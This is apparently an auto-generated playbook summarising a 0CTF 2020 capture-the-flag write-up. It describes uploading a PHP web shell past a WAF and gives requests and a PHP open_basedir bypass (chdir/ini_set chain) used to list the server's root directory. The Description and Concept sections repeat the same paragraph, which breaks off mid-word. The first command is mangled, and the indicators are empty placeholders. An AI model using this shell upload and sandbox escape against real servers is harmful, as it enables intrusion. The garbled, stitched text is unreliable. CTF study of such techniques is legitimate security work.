# cloud computing

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-91546CDF3EF22811`
> Repository: perfectblue/ctf-writeups
> Original path: 2020/0CTF-quals/cloud_computing/README.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2020/0CTF-quals/cloud_computing/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** 2020
**Difficulty:** 

## Description

cloud computing v1 ================== First, we upload a php shell. We need to bypass the PHP waf, so we use the unicode character trick: There is a lot of disable_functions restictions. We notice we have a open_basedir restriction, so we try some of the basedir bypasses found online. The one that ends up working is https://twitter.com/eboda_/status/1113839230608797696 We have to run all the commands in a single request. This bypasses the basedir. We can download a image flag in /flag.img and extract a PNG from it using binwalk which contains the flag. There is also a interesting binary at /agent which will be useful later. cloud computing v2 ================== We can use the same shell from the previous challenge but the open_basedir bypass doesn't work since we don't have chdir. However we can use file_get_contents to check localhost/ and notice there is a custom webserver running. Thi

## Concept

cloud computing v1 ================== First, we upload a php shell. We need to bypass the PHP waf, so we use the unicode character trick: There is a lot of disable_functions restictions. We notice we have a open_basedir restriction, so we try some of the basedir bypasses found online. The one that ends up working is https://twitter.com/eboda_/status/1113839230608797696 We have to run all the commands in a single request. This bypasses the basedir. We can download a image flag in /flag.img and extract a PNG from it using binwalk which contains the flag. There is also a interesting binary at /agent which will be useful later. cloud computing v2 ================== We can use the same shell from the previous challenge but the open_basedir bypass doesn't work since we don't have chdir. However we can use file_get_contents to check localhost/ and notice there is a custom webserver running. Thi

## Objective

Reproduce the documented solution for cloud computing and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

file, binwalk

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** >>> print requests.get("http://pwnable.org:47780/", params={"action": "upload", "data": '>> print requests.get("http://pwnable.org:47780/", params={"action": "shell", "1": "echo 1;"}).text
1

>>> print requests.get("http://pwnable.org:47780/", params={"action": "shell", "1": 'var_dump(scandir("sandbox/805fb7200ba4a2dea98877874d1db5185e6c5e2a/"));'}).text
array(3) {
  [0]=>
  string(1) "."
  [1]=>
  string(2) ".."
  [2]=>
  string(9) "index.php"
}

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
chdir("sandbox/8ddd028c8f68d41d6d562447956a5905e68665c2/");var_dump(mkdir("test"));

chdir("sandbox/8ddd028c8f68d41d6d562447956a5905e68665c2/");var_dump(chdir("test"));
ini_set("open_basedir", "..");
chdir("..");chdir("..");chdir("..");chdir("..");chdir("..");chdir("..");chdir("..");
ini_set("open_basedir", "/");var_dump(scandir("/"));

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2020/0CTF-quals/cloud_computing/README.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2020/0CTF-quals/cloud_computing/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
